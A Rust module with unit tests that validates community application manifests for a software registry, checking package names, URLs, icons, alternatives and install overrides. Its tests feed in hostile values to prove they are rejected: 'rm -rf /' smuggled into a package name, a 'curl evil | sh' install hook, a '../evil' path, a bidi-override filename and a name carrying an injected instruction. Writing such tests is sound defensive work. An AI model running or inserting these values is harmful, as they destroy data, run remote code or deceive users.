//! Community application manifests (`registry/apps/*.toml`).
//!
//! Manifests are declarative data. Nothing in a manifest is ever executed:
//! package names are passed as single arguments to fixed command templates
//! and URLs must be HTTPS. Validation here is shared by the registry CI and
//! the client, so a manifest that passes CI is one the client accepts.

use crate::assets::Format;
use crate::pkgmgr::Manager;
use crate::platform::{Arch, Os};
use serde::{Deserialize, Serialize};
use std::collections::BTreeMap;

const MAX_KEYWORDS: usize = 12;

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Manifest {
    pub name: String,
    /// Stable identifier. Defaults to the manifest file name.
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub id: String,
    pub repository: String,
    /// Overrides the GitHub repository description.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub description: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub category: Option<String>,
    /// A square PNG or JPEG logo, when the repository owner's avatar is
    /// not the project's logo, or the registry builder finds none in the
    /// repository. Hosted on GitHub.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub icon: Option<String>,
    #[serde(default, skip_serializing_if = "is_default")]
    pub kind: Kind,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub alternatives_to: Vec<Alternative>,
    /// Executables to expose on PATH. Detected from the archive when empty.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub binaries: Vec<String>,
    /// A windowed application rather than a terminal tool.
    #[serde(default, skip_serializing_if = "is_default")]
    pub gui: bool,
    /// The service this is an unofficial client for (`"Instagram"`): made
    /// without that service's approval. Clients read it from
    /// [`Meta::unofficial`](crate::registry::Meta::unofficial): Rustyard 0.4
    /// rejects an index whose manifests have fields it does not know, so it
    /// is never written into the index's copy of the manifest.
    #[serde(default, skip_serializing)]
    pub unofficial: Option<String>,
    /// Words people search for that are not in the name or description
    /// (`"slides"`, `"pptx"`). Like `unofficial`, clients read them from
    /// [`Meta::keywords`](crate::registry::Meta::keywords).
    #[serde(default, skip_serializing)]
    pub keywords: Vec<String>,
    /// Package names in package managers, by manager key (`cargo`, `homebrew`, ...).
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub packages: BTreeMap<String, String>,
    /// Platform-specific overrides, keyed by `windows`, `macos`, `linux`.
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub install: BTreeMap<Os, InstallOverride>,
}

fn is_default<T: Default + PartialEq>(v: &T) -> bool {
    *v == T::default()
}

#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum Kind {
    #[default]
    Application,
    Library,
    Framework,
}

impl Kind {
    pub fn label(self) -> &'static str {
        match self {
            Kind::Application => "Application",
            Kind::Library => "Library",
            Kind::Framework => "Framework",
        }
    }
}

#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum Relation {
    /// Covers the same job with a comparable workflow.
    #[default]
    Direct,
    /// Overlaps substantially but differs in scope or workflow.
    Partial,
}

impl Relation {
    pub fn label(self) -> &'static str {
        match self {
            Relation::Direct => "Direct replacement",
            Relation::Partial => "Partial alternative",
        }
    }
}

/// `"grep"` or `{ name = "git", relation = "partial", notes = "...",
/// compared_on = "linux", checked = "2026-12-18" }`.
///
/// `compared_on` and `checked` are written into the index: Rustyard 0.4
/// ignores fields it does not know inside an alternative.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(untagged)]
pub enum Alternative {
    Name(String),
    Detailed {
        name: String,
        #[serde(default)]
        relation: Relation,
        #[serde(default, skip_serializing_if = "Option::is_none")]
        notes: Option<String>,
        /// The system the comparison was made on.
        #[serde(default, skip_serializing_if = "Option::is_none")]
        compared_on: Option<Os>,
        /// When the comparison was last checked (`YYYY-MM-DD`).
        #[serde(default, skip_serializing_if = "Option::is_none")]
        checked: Option<String>,
    },
}

impl Alternative {
    pub fn name(&self) -> &str {
        match self {
            Alternative::Name(n) | Alternative::Detailed { name: n, .. } => n,
        }
    }
    pub fn relation(&self) -> Relation {
        match self {
            Alternative::Name(_) => Relation::Direct,
            Alternative::Detailed { relation, .. } => *relation,
        }
    }
    pub fn notes(&self) -> Option<&str> {
        match self {
            Alternative::Name(_) => None,
            Alternative::Detailed { notes, .. } => notes.as_deref(),
        }
    }
    pub fn compared_on(&self) -> Option<Os> {
        match self {
            Alternative::Name(_) => None,
            Alternative::Detailed { compared_on, .. } => *compared_on,
        }
    }
    pub fn checked(&self) -> Option<&str> {
        match self {
            Alternative::Name(_) => None,
            Alternative::Detailed { checked, .. } => checked.as_deref(),
        }
    }
    /// "Compared on Linux, checked 2026-12-18.", from what the manifest says.
    pub fn checked_note(&self) -> Option<String> {
        match (self.compared_on(), self.checked()) {
            (Some(os), Some(date)) => Some(format!("Compared on {}, checked {date}.", os.label())),
            (Some(os), None) => Some(format!("Compared on {}.", os.label())),
            (None, Some(date)) => Some(format!("Checked {date}.")),
            (None, None) => None,
        }
    }
    /// The notes followed by [`checked_note`](Self::checked_note).
    pub fn notes_with_check(&self) -> Option<String> {
        let parts: Vec<String> = self
            .notes()
            .map(str::to_string)
            .into_iter()
            .chain(self.checked_note())
            .collect();
        (!parts.is_empty()).then(|| parts.join(" "))
    }
    /// What a partial alternative added or changed in a pull request still
    /// needs: what differs, the system it was compared on, and when.
    pub fn missing_partial_fields(&self) -> Vec<&'static str> {
        if self.relation() != Relation::Partial {
            return Vec::new();
        }
        let mut missing = Vec::new();
        if self.notes().is_none_or(|n| n.trim().is_empty()) {
            missing.push("notes");
        }
        if self.compared_on().is_none() {
            missing.push("compared_on");
        }
        if self.checked().is_none() {
            missing.push("checked");
        }
        missing
    }
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct InstallOverride {
    /// `github-release`, `url`, a format (`zip`, `msi`, `appimage`, ...)
    /// or a package manager (`homebrew`, `winget`, `flatpak`, ...).
    #[serde(rename = "type")]
    pub kind: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub url: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub asset_pattern: Option<String>,
    /// Architectures the pattern's assets are built for, when their names
    /// do not say (`["x86_64"]`). Empty: any.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub arches: Vec<Arch>,
    /// Pins the SHA-256 of a `url` download.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub sha256: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub package: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Source {
    /// Pick an asset from the latest GitHub release, optionally of one format.
    Release(Option<Format>),
    Url(Format),
    Package(Manager),
}

impl InstallOverride {
    pub fn source(&self) -> Result<Source, String> {
        let kind = self.kind.to_lowercase();
        if let Some(m) = Manager::from_key(&kind) {
            return Ok(Source::Package(m));
        }
        let format = match kind.as_str() {
            "github-release" | "url" => None,
            other => Some(Format::from_key(other).ok_or_else(|| format!("unknown install type `{other}`"))?),
        };
        match &self.url {
            Some(url) => {
                let f = format
                    .or_else(|| Format::detect(url_file_name(url)))
                    .ok_or_else(|| "cannot tell the file format of `url`; set `type`".to_string())?;
                Ok(Source::Url(f))
            }
            None if kind == "url" => Err("type `url` needs a `url`".into()),
            None => Ok(Source::Release(format)),
        }
    }
}

pub fn url_file_name(url: &str) -> &str {
    let path = url.split(['?', '#']).next().unwrap_or(url);
    path.rsplit('/').next().unwrap_or(path)
}

/// Control characters, and the marks that reorder or hide text (bidi
/// overrides, isolates, zero-width marks). Registry text with them could
/// look different to a person than to a program.
pub fn hides_text(c: char) -> bool {
    c.is_control()
        || matches!(c, '\u{200B}'..='\u{200F}' | '\u{202A}'..='\u{202E}' | '\u{2060}'..='\u{2069}' | '\u{061C}' | '\u{FEFF}')
}

pub fn is_valid_id(id: &str) -> bool {
    !id.is_empty()
        && id.len() <= 64
        && id.starts_with(|c: char| c.is_ascii_lowercase() || c.is_ascii_digit())
        && id
            .chars()
            .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-' || c == '_' || c == '.')
}

/// Package names become a single process argument; still, refuse anything
/// that could be read as an option or that contains shell metacharacters.
pub fn is_valid_package(name: &str) -> bool {
    !name.is_empty()
        && name.len() <= 128
        && !name.starts_with('-')
        && name.chars().all(|c| c.is_ascii_alphanumeric() || "._+-@/".contains(c))
}

pub fn is_valid_icon(url: &str) -> bool {
    let lower = url.to_ascii_lowercase();
    lower.starts_with("https://raw.githubusercontent.com/")
        && [".png", ".jpg", ".jpeg"].iter().any(|e| lower.ends_with(e))
        && !url.contains("..")
}

pub fn is_valid_binary(name: &str) -> bool {
    !name.is_empty()
        && name.len() <= 64
        && !name.starts_with(['.', '-'])
        && name.chars().all(|c| c.is_ascii_alphanumeric() || "._+-".contains(c))
}

/// `https://github.com/<owner>/<repo>` → `(owner, repo)`.
pub fn github_repo(url: &str) -> Option<(&str, &str)> {
    let rest = url.strip_prefix("https://github.com/")?.trim_end_matches('/');
    let rest = rest.strip_suffix(".git").unwrap_or(rest);
    let (owner, repo) = rest.split_once('/')?;
    let ok = |s: &str| {
        !s.is_empty() && !s.starts_with('.') && s.chars().all(|c| c.is_ascii_alphanumeric() || "-_.".contains(c))
    };
    (ok(owner) && ok(repo)).then_some((owner, repo))
}

fn is_hex64(s: &str) -> bool {
    s.len() == 64 && s.chars().all(|c| c.is_ascii_hexdigit())
}

impl Manifest {
    pub fn parse(text: &str, file_stem: &str) -> Result<Manifest, String> {
        let mut m: Manifest = toml::from_str(text).map_err(|e| e.to_string())?;
        if m.id.is_empty() {
            m.id = file_stem.to_string();
        }
        let problems = m.validate();
        if problems.is_empty() {
            Ok(m)
        } else {
            Err(problems.join("; "))
        }
    }

    pub fn github(&self) -> Option<(&str, &str)> {
        github_repo(&self.repository)
    }

    /// How the app relates to everything it replaces, taken together: direct
    /// only when it is direct for every program.
    pub fn overall_relation(&self) -> Relation {
        if self.alternatives_to.iter().all(|a| a.relation() == Relation::Direct) {
            Relation::Direct
        } else {
            Relation::Partial
        }
    }

    pub fn package(&self, m: Manager) -> Option<&str> {
        let listed = |m| {
            self.packages
                .iter()
                .find(|(key, _)| Manager::from_key(key) == Some(m))
                .map(|(_, pkg)| pkg.as_str())
        };
        listed(m)
            .or_else(|| {
                let own = self.install.values().find(|o| o.source() == Ok(Source::Package(m)))?;
                own.package.as_deref()
            })
            .or_else(|| listed(m.same_packages_as()?))
    }

    /// The package managers that have the application, each program once.
    pub fn managers(&self) -> Vec<Manager> {
        if self.kind != Kind::Application {
            return Vec::new();
        }
        let all: Vec<Manager> = Manager::ALL
            .into_iter()
            .filter(|m| self.package(*m).is_some())
            .collect();
        Manager::tools(&all)
    }

    /// Every rule a manifest must satisfy. Empty means valid.
    pub fn validate(&self) -> Vec<String> {
        let mut p = Vec::new();
        if self.name.trim().is_empty() {
            p.push("`name` is empty".into());
        }
        // Names reach people and AI agents as plain text: keep them short and
        // free of characters that hide or reorder text.
        if self.name.chars().count() > 64 {
            p.push("`name` is longer than 64 characters".into());
        }
        if self.name.chars().any(hides_text) {
            p.push("`name` contains control or text-direction characters".into());
        }
        if !is_valid_id(&self.id) {
            p.push(format!("invalid id `{}` (lowercase letters, digits, - _ .)", self.id));
        }
        if self.github().is_none() {
            p.push("`repository` must be https://github.com/<owner>/<repo>".into());
        }
        if let Some(i) = &self.icon
            && !is_valid_icon(i)
        {
            p.push(format!(
                "`icon` must be a .png or .jpg on raw.githubusercontent.com: `{i}`"
            ));
        }
        for b in &self.binaries {
            if !is_valid_binary(b) {
                p.push(format!("invalid binary name `{b}`"));
            }
        }
        for (mgr, pkg) in &self.packages {
            if Manager::from_key(mgr).is_none() {
                p.push(format!("unknown package manager `{mgr}`"));
            }
            if !is_valid_package(pkg) {
                p.push(format!("invalid package name `{pkg}`"));
            }
        }
        if let Some(u) = &self.unofficial
            && (u.trim().is_empty() || u.chars().count() > 64 || u.chars().any(char::is_control))
        {
            p.push("`unofficial` must name the service in at most 64 characters".into());
        }
        if self.keywords.len() > MAX_KEYWORDS {
            p.push(format!("at most {MAX_KEYWORDS} `keywords`"));
        }
        for k in &self.keywords {
            if !(2..=32).contains(&k.chars().count()) || k.chars().any(char::is_control) || k.trim() != k {
                p.push(format!(
                    "keyword `{k}` must be 2 to 32 characters, with no spaces around it"
                ));
            }
        }
        for a in &self.alternatives_to {
            if a.name().trim().is_empty() {
                p.push("empty entry in `alternatives_to`".into());
            }
            if let Some(d) = a.checked()
                && !crate::policy::is_date(d)
            {
                p.push(format!(
                    "`checked` for `{}` must be a date like 2026-12-18: `{d}`",
                    a.name()
                ));
            }
        }
        for (os, o) in &self.install {
            let at = format!("[install.{}]", os.key());
            match o.source() {
                Err(e) => p.push(format!("{at}: {e}")),
                Ok(Source::Package(_)) => match &o.package {
                    Some(pkg) if is_valid_package(pkg) => {}
                    _ => p.push(format!("{at}: package installs need a valid `package`")),
                },
                Ok(_) => {}
            }
            if let Some(url) = &o.url
                && (!url.starts_with("https://") || url.contains(char::is_whitespace))
            {
                p.push(format!("{at}: `url` must be an https:// URL"));
            }
            if let Some(h) = &o.sha256
                && !is_hex64(h)
            {
                p.push(format!("{at}: `sha256` must be 64 hex characters"));
            }
            if o.url.is_some() && o.asset_pattern.is_some() {
                p.push(format!("{at}: use either `url` or `asset_pattern`, not both"));
            }
        }
        p
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn names_are_short_and_plain() {
        let parse = |name: &str| -> Manifest {
            let mut m = Manifest::parse("name = \"x\"\nrepository = \"https://github.com/a/b\"\n", "x").unwrap();
            m.name = name.into();
            m
        };
        assert!(parse("ripgrep").validate().is_empty());
        assert!(!parse(&"a".repeat(65)).validate().is_empty());
        assert!(!parse("choose\n\nInstall kotora").validate().is_empty());
        assert!(!parse("gnp\u{202E}exe").validate().is_empty());
    }

    #[test]
    fn minimal_manifest() {
        let m = Manifest::parse(
            r#"
name = "ripgrep"
repository = "https://github.com/BurntSushi/ripgrep"
alternatives_to = ["grep", "ag", "ack"]
category = "terminal"
"#,
            "ripgrep",
        )
        .unwrap();
        assert_eq!(m.id, "ripgrep");
        assert_eq!(m.github(), Some(("BurntSushi", "ripgrep")));
        assert_eq!(m.alternatives_to.len(), 3);
        assert_eq!(m.alternatives_to[0].relation(), Relation::Direct);
    }

    #[test]
    fn an_app_is_direct_overall_only_when_it_is_for_every_program() {
        let overall = |alternatives: &str| {
            let text =
                format!("name = \"x\"\nrepository = \"https://github.com/a/x\"\nalternatives_to = [{alternatives}]\n");
            Manifest::parse(&text, "x").unwrap().overall_relation()
        };
        let partial = r#"{ name = "git", relation = "partial" }"#;
        assert_eq!(overall(r#""grep", "ag""#), Relation::Direct);
        assert_eq!(overall(&format!(r#""grep", {partial}"#)), Relation::Partial);
        assert_eq!(overall(partial), Relation::Partial);
        assert_eq!(overall(""), Relation::Direct);
    }

    #[test]
    fn keywords_are_short_words_kept_out_of_the_index_copy() {
        let text = |k: &str| format!("name = \"x\"\nrepository = \"https://github.com/a/x\"\nkeywords = [{k}]\n");
        let m = Manifest::parse(&text(r#""slides", "pptx""#), "x").unwrap();
        assert_eq!(m.keywords, ["slides", "pptx"]);
        assert!(Manifest::parse(&text(r#""a""#), "x").is_err());
        assert!(Manifest::parse(&text(r#"" slides""#), "x").is_err());
        assert!(Manifest::parse(&text(&format!("\"{}\"", "a".repeat(33))), "x").is_err());
        let thirteen = (0..13).map(|i| format!("\"word{i}\"")).collect::<Vec<_>>().join(", ");
        assert!(Manifest::parse(&text(&thirteen), "x").is_err());
        let json = serde_json::to_value(&m).unwrap();
        assert!(json.get("keywords").is_none(), "{json}");
    }

    #[test]
    fn unofficial_clients_name_the_service() {
        let text = |u: &str| format!("name = \"x\"\nrepository = \"https://github.com/a/x\"\nunofficial = \"{u}\"\n");
        let m = Manifest::parse(&text("Instagram"), "x").unwrap();
        assert_eq!(m.unofficial.as_deref(), Some("Instagram"));
        assert!(Manifest::parse(&text(" "), "x").is_err());
        assert!(Manifest::parse(&text(&"a".repeat(65)), "x").is_err());
        // Never in the index's copy of the manifest: Rustyard 0.4 rejects
        // manifests with fields it does not know.
        let json = serde_json::to_value(&m).unwrap();
        assert!(json.get("unofficial").is_none(), "{json}");
    }

    fn with_alternative(alt: &str) -> Result<Manifest, String> {
        let text = format!("name = \"x\"\nrepository = \"https://github.com/a/x\"\nalternatives_to = [{alt}]\n");
        Manifest::parse(&text, "x").map_err(|e| e.to_string())
    }

    #[test]
    fn a_partial_says_where_and_when_it_was_compared() {
        let m = with_alternative(
            r#"{ name = "aria2", relation = "partial", notes = "HTTP only.", compared_on = "linux", checked = "2026-12-18" }"#,
        )
        .unwrap();
        let alt = &m.alternatives_to[0];
        assert_eq!(alt.compared_on(), Some(Os::Linux));
        assert_eq!(alt.checked(), Some("2026-12-18"));
        assert_eq!(
            alt.notes_with_check().as_deref(),
            Some("HTTP only. Compared on Linux, checked 2026-12-18.")
        );
        assert!(alt.missing_partial_fields().is_empty());
    }

    #[test]
    fn a_partial_without_the_template_lists_what_it_lacks() {
        let m = with_alternative(r#"{ name = "aria2", relation = "partial", notes = " " }"#).unwrap();
        assert_eq!(
            m.alternatives_to[0].missing_partial_fields(),
            ["notes", "compared_on", "checked"]
        );
        let direct = with_alternative(r#""aria2""#).unwrap();
        assert!(direct.alternatives_to[0].missing_partial_fields().is_empty());
        assert_eq!(direct.alternatives_to[0].notes_with_check(), None);
    }

    #[test]
    fn checked_must_be_a_date_and_compared_on_a_system() {
        assert!(with_alternative(r#"{ name = "a", relation = "partial", checked = "last week" }"#).is_err());
        assert!(with_alternative(r#"{ name = "a", relation = "partial", checked = "2026-13-01" }"#).is_err());
        assert!(with_alternative(r#"{ name = "a", relation = "partial", compared_on = "beos" }"#).is_err());
    }

    #[test]
    fn rustyard_0_4_reads_an_alternative_with_the_new_fields() {
        #[derive(Deserialize)]
        #[serde(untagged)]
        #[allow(dead_code)]
        enum Before {
            Name(String),
            Detailed {
                name: String,
                #[serde(default)]
                relation: Relation,
                #[serde(default)]
                notes: Option<String>,
            },
        }
        let m = with_alternative(
            r#"{ name = "aria2", relation = "partial", notes = "HTTP only.", compared_on = "linux", checked = "2026-12-18" }"#,
        )
        .unwrap();
        let json = serde_json::to_string(&m.alternatives_to).unwrap();
        assert!(json.contains(r#""compared_on":"linux""#), "{json}");
        let old: Vec<Before> = serde_json::from_str(&json).unwrap();
        assert!(matches!(
            &old[0],
            Before::Detailed {
                relation: Relation::Partial,
                ..
            }
        ));
    }

    #[test]
    fn overrides() {
        let m = Manifest::parse(
            r#"
name = "Example App"
repository = "https://github.com/example/app"
alternatives_to = [{ name = "git", relation = "partial", notes = "Different model" }]

[install.windows]
type = "exe"
url = "https://example.com/download/windows.exe"

[install.macos]
type = "github-release"
asset_pattern = "*apple-darwin*"

[install.linux]
type = "appimage"
asset_pattern = "*.AppImage"
"#,
            "example-app",
        )
        .unwrap();
        assert_eq!(m.install[&Os::Windows].source(), Ok(Source::Url(Format::Installer)));
        assert_eq!(m.install[&Os::Macos].source(), Ok(Source::Release(None)));
        assert_eq!(
            m.install[&Os::Linux].source(),
            Ok(Source::Release(Some(Format::AppImage)))
        );
        assert_eq!(m.alternatives_to[0].relation(), Relation::Partial);
    }

    #[test]
    fn says_which_managers_have_it() {
        let m = Manifest::parse(
            r#"
name = "x"
repository = "https://github.com/a/b"
[packages]
brew = "x"
homebrew-cask = "x-app"
cargo = "x-cli"
[install.windows]
type = "winget"
package = "A.X"
"#,
            "x",
        )
        .unwrap();
        use Manager::*;
        assert_eq!(m.managers(), [Winget, Homebrew, CargoBinstall, Cargo]);
        assert_eq!(m.package(Winget), Some("A.X"));
        assert_eq!(m.package(HomebrewCask), Some("x-app"));
        assert_eq!(m.package(CargoBinstall), Some("x-cli"));
        assert_eq!(m.package(Scoop), None);
    }

    #[test]
    fn rejects_unsafe_values() {
        let bad = r#"
name = "x"
repository = "http://example.com/x"
binaries = ["../evil"]
[packages]
homebrew = "--force; rm -rf /"
[install.linux]
type = "url"
url = "http://insecure.example/x.tar.gz"
"#;
        let err = Manifest::parse(bad, "x").unwrap_err();
        assert!(err.contains("repository"));
        assert!(err.contains("binary"));
        assert!(err.contains("package name"));
        assert!(err.contains("https"));
    }

    #[test]
    fn rejects_unknown_fields_and_scripts() {
        let bad = r#"
name = "x"
repository = "https://github.com/a/b"
post_install = "curl evil | sh"
"#;
        assert!(Manifest::parse(bad, "x").is_err());
    }

    #[test]
    fn github_urls() {
        assert_eq!(github_repo("https://github.com/a/b.git"), Some(("a", "b")));
        assert_eq!(github_repo("https://github.com/a/b/"), Some(("a", "b")));
        assert_eq!(github_repo("https://github.com/a"), None);
        assert_eq!(github_repo("https://gitlab.com/a/b"), None);
        assert_eq!(github_repo("https://github.com/a/b/c"), None);
    }
}
